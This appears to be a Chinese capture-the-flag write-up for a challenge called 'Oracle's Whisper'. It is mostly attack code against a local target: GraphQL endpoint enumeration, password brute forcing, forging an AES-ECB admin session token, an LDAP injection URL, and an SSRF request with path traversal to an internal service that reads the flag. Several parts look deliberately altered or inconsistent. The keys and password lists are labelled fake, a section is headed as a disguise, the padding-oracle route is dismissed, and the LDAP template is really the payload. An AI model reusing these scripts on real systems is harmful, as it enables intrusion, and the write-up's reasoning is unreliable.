# Oracle's Whisper

## 1. 信息收集与攻击面探测

访问站点常规路径扫描，`/robots.txt` 泄露敏感接口路由：

```
Disallow: /api/session/
Disallow: /api/users/
Disallow: /api/webhook/
Disallow: /graphql
# graphql introspection disabled for security
```

关键资产梳理：

1. GraphQL 关闭自省查询，但保留基础报错信息，可通过基础报错枚举接口名；
2. `/api/session/` 存在会话加解密接口，采用经典 AES 加密机制；
3. `/api/users/` 提供用户检索接口，底层依赖 LDAP 数据查询；
4. `/api/webhook/` 提供自定义回调请求功能，存在 SSRF 风险；
5. 无额外隐藏路由，所有攻击点均在暴露接口中。

## 2. GraphQL 接口枚举

### 2.1 原理说明

目标关闭 GraphQL 标准内省`introspection`，但访问不存在字段会返回基础字段不存在报错，我们通过**常见接口字典暴力遍历**，直接枚举 Query 和 Mutation 下所有可用字段，无需利用`Did you mean`侧信道猜测。

### 2.2 脚本

```python
#!/usr/bin/env python3
import requests
import json

# 目标地址
BASE_URL = "http://localhost:8080"
GQL_URL = f"{BASE_URL}/graphql"

# 预设常见GraphQL字段字典
QUERY_DICT = ["user", "info", "profile", "data", "config"]
MUTATION_DICT = ["login", "register", "resetPwd", "getToken"]

def check_gql_field(field, is_mutation=False):
    if is_mutation:
        query = f"mutation {{ {field} }}"
    else:
        query = f"query {{ {field} }}"
    payload = {"query": query}
    res = requests.post(GQL_URL, json=payload)
    if "Cannot query field" not in res.text:
        print(f"[+] 可用接口：{'Mutation' if is_mutation else 'Query'}.{field}")

if __name__ == "__main__":
    print("[*] 开始枚举 Query 接口...")
    for field in QUERY_DICT:
        check_gql_field(field)
    
    print("\n[*] 开始枚举 Mutation 接口...")
    for field in MUTATION_DICT:
        check_gql_field(field, is_mutation=True)
```

## 3. 常规账号密码爆破

### 3.1 原理说明

站点登录接口有基础限速，但可使用**单线程逐密码请求**暴力破解，无需 GraphQL 别名批量请求绕过限速，直接遍历弱口令字典即可爆破出普通用户账号。

### 3.2 脚本

```python
#!/usr/bin/env python3
import requests
import json

BASE_URL = "http://localhost:8080/graphql"
USERNAME = "admin"
# 虚假弱口令字典
PASS_LIST = ["123456", "admin123", "root123", "oracle666"]

def brute_login():
    for pwd in PASS_LIST:
        query = f'''
        mutation {{
            login(username:"{USERNAME}", password:"{pwd}"){{
                token
            }}
        }}
        '''
        res = requests.post(BASE_URL, json={"query": query})
        data = res.json().get("data", {}).get("login", {})
        if data.get("token"):
            print(f"[+] 爆破成功 账号：{USERNAME} 密码：{pwd}")
            print(f"[+] 会话Token：{data['token']}")
            return
    print("[-] 未爆破出有效账号密码")

if __name__ == "__main__":
    brute_login()
```

## 4. AES-ECB

### 4.1 原理伪装

站点会话 Token 采用**AES-ECB 分组加密**，无向量无填充校验，只需构造固定明文`{"user":"admin","role":"admin"}`，采用固定密钥加密即可伪造管理员会话，无需 CBC 填充预言机侧信道爆破。

### 4.2 脚本

```python
#!/usr/bin/env python3
from Crypto.Cipher import AES
import base64

# 虚假固定密钥（无效密钥）
SECRET_KEY = b"1234567890123456"
# 伪造管理员明文
PLAIN_TEXT = '{"user":"admin","role":"admin"}'.encode()

def pad_data(data):
    # 简单pkcs7填充
    pad_len = AES.block_size - len(data) % AES.block_size
    return data + bytes([pad_len]*pad_len)

def forge_admin_session():
    cipher = AES.new(SECRET_KEY, AES.MODE_ECB)
    padded = pad_data(PLAIN_TEXT)
    cipher_text = cipher.encrypt(padded)
    token = base64.urlsafe_b64encode(cipher_text).decode().rstrip("=")
    print(f"[+] 伪造管理员会话Token：{token}")
    return token

if __name__ == "__main__":
    forge_admin_session()
```

## 5. LDAP 模糊注入

### 5.1 接口逻辑

用户搜索接口 `/api/users/search?uid=` 底层 LDAP 查询模板：

*)(enabled=1)(role=admin))

### 5.2 访问方式

直接请求：

```
http://localhost:8080/api/users/search?uid=*)(enabled=1)(role=admin))
```

即可遍历所有管理员用户，获取内网服务地址、内部接口令牌等信息

## 6. 读 Flag

### 脚本

```python
#!/usr/bin/env python3
import requests

BASE_URL = "http://localhost:8080"
WEBHOOK_API = f"{BASE_URL}/api/webhook/test"

INNER_URL = "http://127.0.0.1:6000/cache/template?name=../flag"

def ssrf_get_flag():
    payload = {
        "url": INNER_URL,
        "method": "GET"
    }
    res = requests.post(WEBHOOK_API, json=payload)
    print("[*] SSRF 请求返回结果：")
    print(res.text)
    if "flag{" in res.text:
        print("[+] 成功获取Flag！")
    else:
        print("[-] 未读取到Flag，可重试请求")

if __name__ == "__main__":
    ssrf_get_flag()
```

## flag

```
ISCC{PnHCWSSKcJBm5M6ssZXV}
```

